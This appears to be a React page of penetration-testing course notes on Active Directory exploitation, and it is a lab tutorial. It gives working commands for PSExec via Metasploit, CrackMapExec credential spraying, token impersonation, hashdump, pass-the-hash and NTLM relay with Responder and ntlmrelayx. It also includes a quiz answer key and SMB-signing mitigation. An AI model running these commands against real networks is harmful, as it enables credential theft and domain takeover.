import Callout from "@/components/Callout";
import CodeBlock from "@/components/CodeBlock";
import Quiz from "@/components/Quiz";
import Sidebar from "@/components/Sidebar";
import TopNav from "@/components/TopNav";
import VideoSection from "@/components/VideoSection";

const sidebarLinks = [
  { id: "overview", label: "Week 9 Overview" },
  { id: "housekeeping", label: "Housekeeping" },
  { id: "resources", label: "Resources & Blogs" },
  { id: "ad-tactics", label: "Common AD Attack Strategies" },
  { id: "certs", label: "Certifications & Training" },
  { id: "psexec", label: "PSExec Attack" },
  { id: "crackmapexec", label: "CrackMapExec" },
  { id: "tokens", label: "Token Impersonation" },
  { id: "migration", label: "Process Migration" },
  { id: "local-exploits", label: "Local Exploit Suggester" },
  { id: "pass-hash", label: "Pass the Hash" },
  { id: "ntlm-relay", label: "NTLM Relay Attack" },
  { id: "smb-signing", label: "SMB Signing Setup" },
  { id: "challenges", label: "Homework Challenges" },
  { id: "quiz", label: "Quiz" },
];

const quizQuestions = [
  {
    q: "SMB signing is disabled by default in most environments because…",
    options: [
      "It's insecure",
      "It causes performance issues",
      "Microsoft doesn't support it",
    ],
    answer: 1,
  },
  {
    q: "CrackMapExec is used to…",
    options: [
      "Crack hashes offline",
      "Test credentials across multiple machines via SMB",
      "Enumerate DNS records",
    ],
    answer: 1,
  },
  {
    q: "PSExec requires…",
    options: [
      "Only a username",
      "Administrative access to an SMB share",
      "RDP access",
    ],
    answer: 1,
  },
  {
    q: "Token impersonation lets you…",
    options: [
      "Steal tokens and impersonate user sessions",
      "Create new users",
      "Only view tokens",
    ],
    answer: 0,
  },
  {
    q: "Process migration is used to…",
    options: [
      "Move a session to a different process (e.g., 32-bit to 64-bit)",
      "Delete processes",
      "Install software",
    ],
    answer: 0,
  },
  {
    q: "NTLM relay…",
    options: [
      "Cracks hashes offline",
      "Relays captured hashes to authenticate to SMB without cracking",
      "Only works with Kerberos",
    ],
    answer: 1,
  },
  {
    q: "For NTLM relay to work, SMB signing must be…",
    options: ["Enabled", "Disabled", "Set to optional"],
    answer: 1,
  },
  {
    q: "The local exploit suggester is a…",
    options: [
      "Remote attack tool",
      "Post-exploitation module in Metasploit",
      "Password cracker",
    ],
    answer: 1,
  },
  {
    q: "To enable SMB signing, you configure it via…",
    options: [
      "Individual machine settings only",
      "Group Policy Object (GPO)",
      "DNS server",
    ],
    answer: 1,
  },
  {
    q: "The challenge for NTLM relay is to…",
    options: [
      "Crack the hash",
      "Get a full shell using SMB relay (hint: Empire)",
      "Reboot the machine",
    ],
    answer: 1,
  },
];

const bullets =
  "list-disc space-y-1.5 pl-5 text-sm leading-relaxed text-slate-300";

export default function PartNine() {
  return (
    <div className="min-h-screen bg-bg">
      <TopNav subtitle="Part 9 · AD Exploitation" />

      <div className="mx-auto flex max-w-7xl gap-10 px-4 py-10 md:px-8">
        <Sidebar links={sidebarLinks} />

        <main className="min-w-0 flex-1 max-w-3xl">
          {/* ============ OVERVIEW ============ */}
          <section id="overview" className="scroll-mt-24 mb-10">
            <p className="mb-3 inline-block rounded-full border border-accent/30 bg-accent/10 px-3 py-1 text-xs font-semibold text-accent">
              Part 9 · Study Notes
            </p>
            <h1 className="text-3xl md:text-4xl font-extrabold tracking-tight text-white">
              Active Directory <span className="gradient-text">Exploitation</span>
            </h1>
            <p className="mt-4 max-w-2xl text-slate-300">
              Week 9 leverages cracked credentials from LLMNR poisoning to gain
              domain admin. We cover PSExec, CrackMapExec, token impersonation,
              process migration, pass-the-hash, and NTLM relay attacks.
            </p>
            <Callout variant="ethics" title="Lab environment only">
              All techniques demonstrated in your own lab. Never run these attacks
              on networks you don&apos;t own or have explicit permission to test.
            </Callout>
          </section>

          {/* ============ HOUSEKEEPING ============ */}
          <VideoSection id="housekeeping" title="Housekeeping">
            <ul className={bullets}>
              <li>Instructor is leaving their job to start their own venture — will blog about the experience.</li>
              <li><strong>No stream Wednesday, May 29th</strong> — instructor out of town.</li>
              <li>Course may end next week or continue with AD part 3 or move to maintaining access/pivoting/cleanup/legal topics.</li>
              <li>Potential third AD stream covering Kerberoasting, GPP/C passwords, MS17-010 (EternalBlue) if HackTheBox machines get upvoted.</li>
              <li>Started with ~100 viewers, now consistently ~50; mailing list ~500.</li>
              <li>Congratulations to those who stuck it out from week 1.</li>
            </ul>
          </VideoSection>

          {/* ============ RESOURCES ============ */}
          <VideoSection id="resources" title="Resources & Blogs">
            <ul className={bullets}>
              <li><strong>AD Beginner Common Tactics</strong> — &quot;Top 5 ways I got domain admin on your internal network before lunch&quot; (2018, still relevant).</li>
              <li>Covers: NetBIOS/LLMNR poisoning, relay attacks, MS17-010, Kerberoasting, MITM6.</li>
              <li><strong>AD Security</strong> (adsecurity.org) — Sean Metcalf&apos;s site, advanced AD topics.</li>
              <li><strong>Harmj0y&apos;s blog</strong> — Active Directory attacks, Kerberoasting, red teaming.</li>
              <li><strong>Windows Privilege Escalation</strong> — Fuzzy Security &quot;Got Milk&quot; guide (holy grail of Windows privesc).</li>
              <li><strong>Linux Privilege Escalation</strong> — Fuzzy Security Linux guide.</li>
              <li>Tools to know: Sherlock, LinEnum, privchecker.py.</li>
            </ul>
          </VideoSection>

          {/* ============ AD TACTICS ============ */}
          <VideoSection id="ad-tactics" title="Common AD Attack Strategies">
            <ul className={bullets}>
              <li><strong>LLMNR/NBTNS poisoning</strong> — covered last week; capture hash, crack offline, test credentials.</li>
              <li><strong>Testing credentials:</strong> use SMB with PSExec or CrackMapExec; also check web apps using AD auth.</li>
              <li><strong>Relaying hashes:</strong> requires SMB signing disabled (default in most environments for performance).</li>
              <li><strong>Kerberoasting</strong> — extract service tickets, crack offline.</li>
              <li><strong>GPP/C passwords</strong> — Group Policy Preference passwords (encrypted but weak).</li>
              <li><strong>MS17-010 (EternalBlue)</strong> — low-hanging fruit, check for it on every assessment.</li>
              <li><strong>Token impersonation</strong> — covered tonight.</li>
              <li><strong>Low-hanging fruit:</strong> default credentials (e.g., printers with domain admin access — real story).</li>
              <li>Just because you&apos;re not cracking hashes doesn&apos;t mean there isn&apos;t misconfigured access.</li>
            </ul>
          </VideoSection>

          {/* ============ CERTS ============ */}
          <VideoSection id="certs" title="Certifications & Training">
            <ul className={bullets}>
              <li><strong>eLearnSecurity PTX</strong> — Penetration Testing Extreme (advanced tactics, social engineering, AD, red teaming, SQL, Exchange, WSUS).</li>
              <li><strong>eLearnSecurity PTP</strong> — competitor to OSCP; includes LLMNR poisoning, DNS/SMB relay, privilege escalation, AV bypass.</li>
              <li><strong>Pentester Academy — Attacking and Defending Active Directory</strong> — beginner AD course, labs included.</li>
              <li><strong>Pentester Academy — Red Team Labs</strong> — advanced, purely AD hacking.</li>
              <li><strong>HackTheBox ProLabs</strong> — RastaLabs and Offshore (cheapest option, Offshore based on real pentest, excellent reviews).</li>
              <li>These are for knowledge, not HR-worthy certs (unlike OSCP/OSCE).</li>
            </ul>
          </VideoSection>

          {/* ============ PSEXEC ============ */}
          <VideoSection id="psexec" title="PSExec Attack">
            <ul className={bullets}>
              <li><strong>Scenario:</strong> user (Frank Castle) has local admin on Windows 10 machine with SMB share (scans folder).</li>
              <li><strong>Disable Windows Defender</strong> (Virus & threat protection → Manage settings → Turn off real-time protection) — Defender is getting better at catching exploits.</li>
              <li>On Kali, open Metasploit: <code>msfconsole</code>.</li>
              <li>Install CrackMapExec: <code>apt install crackmapexec</code>.</li>
              <li>Use PSExec module:</li>
            </ul>
            <CodeBlock
              label="Metasploit"
              code={`use exploit/windows/smb/psexec`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Set options: <code>RHOSTS</code> (target IP), <code>SMBDomain</code> (Marvel), <code>SMBUser</code> (F Castle), <code>SMBPass</code> (Password1).</li>
              <li><code>show targets</code> — options: automatic, PowerShell, native upload, upload.</li>
              <li>PowerShell target often works when others fail — try all targets.</li>
              <li><code>exploit</code> — if successful, you get a Meterpreter session as SYSTEM.</li>
              <li>PSExec uploads malware via SMB share when you have execute privileges.</li>
            </ul>
          </VideoSection>

          {/* ============ CRACKMAPEXEC ============ */}
          <VideoSection id="crackmapexec" title="CrackMapExec">
            <ul className={bullets}>
              <li>Tool by byt3bl33d3r — amazing for passing credentials around a network.</li>
              <li>Syntax:</li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`crackmapexec smb 192.168.202.0/24 -u administrator -p "Password1" -d Marvel`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Scans entire network with credentials looking for SMB login.</li>
              <li>Shows where you have access — every machine with a login is a target for PSExec.</li>
              <li>Works with both passwords and hashes (pass-the-hash).</li>
              <li>Instructor showed domain admin has access to all machines; Frank only has access to his own.</li>
            </ul>
          </VideoSection>

          {/* ============ TOKENS ============ */}
          <VideoSection id="tokens" title="Token Impersonation">
            <ul className={bullets}>
              <li>Load Incognito module in Meterpreter: <code>load incognito</code>.</li>
              <li><strong>Tokens</strong> = temporary keys allowing access without re-entering credentials.</li>
              <li>Two types: <strong>delegation tokens</strong> (interactive login — RDP, physical) and <strong>impersonation tokens</strong> (network drive, scripts).</li>
              <li>List tokens: <code>list_tokens -u</code> (by user) or <code>list_tokens -g</code> (by group).</li>
              <li>Look for domain admin users in the token list.</li>
              <li>Impersonate token: <code>impersonate_token "MARVEL\\\\Administrator"</code> (double backslashes for escaping).</li>
              <li>Check identity: <code>getuid</code> — now shows as Marvel Administrator.</li>
              <li>Drop to shell: <code>shell</code> → <code>whoami</code> shows Marvel Administrator.</li>
              <li>From here, you can run commands as domain admin (add users, change passwords if net commands allowed).</li>
              <li>Some environments prevent net commands affecting domain from non-DC machines.</li>
            </ul>
          </VideoSection>

          {/* ============ MIGRATION ============ */}
          <VideoSection id="migration" title="Process Migration">
            <ul className={bullets}>
              <li><strong>Architecture mismatch:</strong> Meterpreter session was x86 on x64 Windows — limited functionality.</li>
              <li><code>sysinfo</code> shows architecture mismatch.</li>
              <li>Migrate to a 64-bit process running as SYSTEM: <code>ps</code> to list processes.</li>
              <li>Good targets: <strong>Service Host</strong> (svchost.exe) — Rory&apos;s recommendation.</li>
              <li>Migrate: <code>migrate [PID]</code> (e.g., <code>migrate 1076</code>).</li>
              <li>Wrong process can crash the session or machine.</li>
              <li>After migration: <code>sysinfo</code> shows x64 Meterpreter on x64 architecture.</li>
              <li>Now <code>hashdump</code> works — dumps local SAM hashes.</li>
              <li>Local hashes useful if all machines imaged with same base image (same local admin password across network).</li>
            </ul>
          </VideoSection>

          {/* ============ LOCAL EXPLOITS ============ */}
          <VideoSection id="local-exploits" title="Local Exploit Suggester">
            <ul className={bullets}>
              <li><strong>Post-exploitation module:</strong> <code>use post/multi/recon/local_exploit_suggester</code>.</li>
              <li>Set <code>SESSION</code> to your Meterpreter session ID.</li>
              <li><code>run</code> — collects potential local exploits for the system.</li>
              <li>Suggests privilege escalation exploits (if you can&apos;t get SYSTEM other ways).</li>
              <li>Use suggested exploits: <code>use exploit/windows/smb/ms17_010_eternalblue</code> (example).</li>
              <li>Useful on CTF/HackTheBox when standard privesc fails.</li>
            </ul>
          </VideoSection>

          {/* ============ PASS HASH ============ */}
          <VideoSection id="pass-hash" title="Pass the Hash">
            <ul className={bullets}>
              <li>With local SAM hashes, you can pass them around without knowing passwords.</li>
              <li><strong>Method 1: CrackMapExec with hash</strong></li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`crackmapexec smb 192.168.202.134 -u administrator -H [HASH]`}
            />
            <ul className={`${bullets} mt-4`}>
              <li><strong>Method 2: PSExec with hash</strong></li>
            </ul>
            <CodeBlock
              label="Metasploit"
              code={`set SMBUser administrator\nset SMBPass [HASH]\nunset SMBDomain\nexploit`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Instructor had issues getting pass-the-hash working in lab (account inactive or machine issues).</li>
              <li>Concept is sound — use local admin hashes to access other machines if same image used across network.</li>
            </ul>
          </VideoSection>

          {/* ============ NTLM RELAY ============ */}
          <VideoSection id="ntlm-relay" title="NTLM Relay Attack">
            <ul className={bullets}>
              <li><strong>Concept:</strong> instead of cracking hashes offline, relay them to another machine to authenticate.</li>
              <li>Requires <strong>SMB signing disabled</strong> (common for performance).</li>
              <li><strong>Setup:</strong> fourth machine (Windows 10 for Peter Parker), join to domain, make Frank Castle local admin on it, create scans SMB share.</li>
              <li><strong>Disable SMB signing via GPO:</strong></li>
            </ul>
            <CodeBlock
              label="Server 2016"
              code={`gpmc.msc\nDefault Domain Policy → Edit\nComputer Configuration → Policies → Windows Settings → Security Settings → Local Policies → Security Options\nMicrosoft network client: Digitally sign communications (always) → Disabled\nMicrosoft network client: Digitally sign communications (if server agrees) → Disabled`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Run <code>gpupdate /force</code> or reboot machines to apply policy.</li>
              <li><strong>Responder config:</strong> edit <code>Responder.conf</code> — set <code>SMB = Off</code>, <code>HTTP = Off</code> (we only want to capture, not serve).</li>
              <li>Run Responder: <code>python responder.py -I eth0 -rdw</code>.</li>
              <li><strong>NTLM relay:</strong> in another terminal, run <code>ntlmrelayx.py</code>.</li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`cd /opt/Impacket/examples\necho "192.168.202.138" > targets.txt\npython ntlmrelayx.py -tf targets.txt -smb2support`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Trigger hash: on Frank&apos;s machine, attempt to connect to attacker IP (e.g., <code>\\\\192.168.202.128</code>).</li>
              <li>Responder captures hash → ntlmrelayx relays it to target (Peter Parker&apos;s machine at 192.168.202.138).</li>
              <li>Result: <code>Marvel\\F Castle</code> succeeded with authentication to target.</li>
              <li>Automatically dumps local SAM hashes from target (administrator, Peter).</li>
              <li>Now you have hashes to crack or pass-the-hash.</li>
              <li><strong>Key advantage:</strong> no need to crack — relay authenticates directly.</li>
            </ul>
          </VideoSection>

          {/* ============ SMB SIGNING ============ */}
          <VideoSection id="smb-signing" title="SMB Signing Setup">
            <ul className={bullets}>
              <li>Default: SMB signing disabled (causes performance hit, admins avoid enabling).</li>
              <li><strong>Enable via GPO:</strong></li>
            </ul>
            <CodeBlock
              label="GPO Path"
              code={`Computer Configuration → Policies → Windows Settings → Security Settings → Local Policies → Security Options\nMicrosoft network client: Digitally sign communications (always) → Enabled\nMicrosoft network server: Digitally sign communications (always) → Enabled`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Prevents NTLM relay attacks — mitigates one of the top AD attack vectors.</li>
              <li>Trade-off: performance vs security.</li>
            </ul>
          </VideoSection>

          {/* ============ CHALLENGES ============ */}
          <VideoSection id="challenges" title="Homework Challenges">
            <ul className={bullets}>
              <li><strong>Challenge 1:</strong> Take the NTLM relay proof of concept further — get a full shell using SMB relay.</li>
              <li>Hint: <strong>Empire</strong> is commonly used for this (many articles reference it).</li>
              <li>Try with Meterpreter as well, but Empire is the documented path.</li>
              <li><strong>Challenge 2:</strong> Explore other Meterpreter extensions: <code>load powershell</code>, <code>load python</code>, <code>load mimikatz</code> (Kiwi), <code>load mimikittenz</code>.</li>
              <li>Learn what each can do (credential dumping, golden tickets, Wi-Fi profiles, LSA secrets).</li>
              <li><strong>Challenge 3:</strong> On HackTheBox, upvote <strong>Active</strong> and <strong>Blue</strong> machines for potential AD part 3 covering Kerberoasting, GPP/C passwords, MS17-010.</li>
            </ul>
          </VideoSection>

          {/* ============ QUIZ ============ */}
          <section id="quiz" className="scroll-mt-24">
            <h2 className="mb-6 text-2xl font-bold text-white">
              Week 9 <span className="gradient-text">Quiz</span>
            </h2>
            <Quiz questions={quizQuestions} />
          </section>
        </main>
      </div>
    </div>
  );
}
